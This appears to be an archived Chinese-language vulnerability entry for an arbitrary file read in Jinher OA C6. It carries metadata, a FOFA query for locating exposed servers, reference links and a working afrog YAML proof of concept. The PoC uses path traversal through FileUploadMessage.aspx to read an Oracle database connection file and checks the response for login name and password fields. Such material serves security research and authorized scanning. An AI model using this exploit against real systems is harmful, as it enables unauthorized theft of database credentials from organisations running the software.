---
title: 'jinher-oa-c6-fileuploadmessage-fileread: 金和OA C6 fileuploadmessage 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinher-oa-c6-fileuploadmessage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-oa-c6-fileuploadmessage-fileread.yaml
biupoc_url: https://poc.biu.life/ti/kWSa_Zr8WSGlvkNCQw1ju5drxUlI5bdSfIzR7jGNE4aAT8sUaNy2xT0t7b6R9hR2Mbl6vYkWtGkvnRVPB3s1BMvhF63u884WDCeaes3iD-Vhw50n1-xOmBOJ-cEuXFMkgiTh9AoMzq4
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-download.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_C6_UploadFileDownLoadnew%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2301_80127209/article/details/140049021
- https://www.cnblogs.com/hmesed/p/16285307.html
- https://www.ddpoc.com/DVB-2023-5282.html
- https://blog.csdn.net/weixin_43167326/article/details/139975857
- https://zhuanlan.zhihu.com/p/669821697
---

# jinher-oa-c6-fileuploadmessage-fileread: 金和OA C6 fileuploadmessage 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kWSa_Zr8WSGlvkNCQw1ju5drxUlI5bdSfIzR7jGNE4aAT8sUaNy2xT0t7b6R9hR2Mbl6vYkWtGkvnRVPB3s1BMvhF63u884WDCeaes3iD-Vhw50n1-xOmBOJ-cEuXFMkgiTh9AoMzq4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinher-oa-c6-fileuploadmessage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="金和网络-金和OA"

## PoC

```yaml
id: jinher-oa-c6-fileuploadmessage-fileread

info:
  name: 金和OA C6 fileuploadmessage 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |-
    fofa: app="金和网络-金和OA"
  tags: jinher,oa,fileread
  created: 2024/02/29

rules:
  r0:
    request:
      method: GET
      path: /C6/JHSoft.WCF/FunctionNew/FileUploadMessage.aspx?filename=../../../C6/JhSoft.Web.Dossier.JG/JhSoft.Web.Dossier.JG/XMLFile/OracleDbConn.xml
    expression: response.status == 200 && response.body.bcontains(b'<DbLoginName>') && response.body.bcontains(b'<DbLoginPass>')
expression: r0()
```

独立文件：[`pocs/2025/2025_jinher-oa-c6-fileuploadmessage-fileread-金和oa-c6-fileuploadmessage-任意文件读取漏洞.yaml`](../../pocs/2025/2025_jinher-oa-c6-fileuploadmessage-fileread-金和oa-c6-fileuploadmessage-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-oa-c6-fileuploadmessage-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E5%92%8COA-C6-download.jsp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA_C6_UploadFileDownLoadnew%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/2301_80127209/article/details/140049021
- https://www.cnblogs.com/hmesed/p/16285307.html
- https://www.ddpoc.com/DVB-2023-5282.html
- https://blog.csdn.net/weixin_43167326/article/details/139975857
- https://zhuanlan.zhihu.com/p/669821697
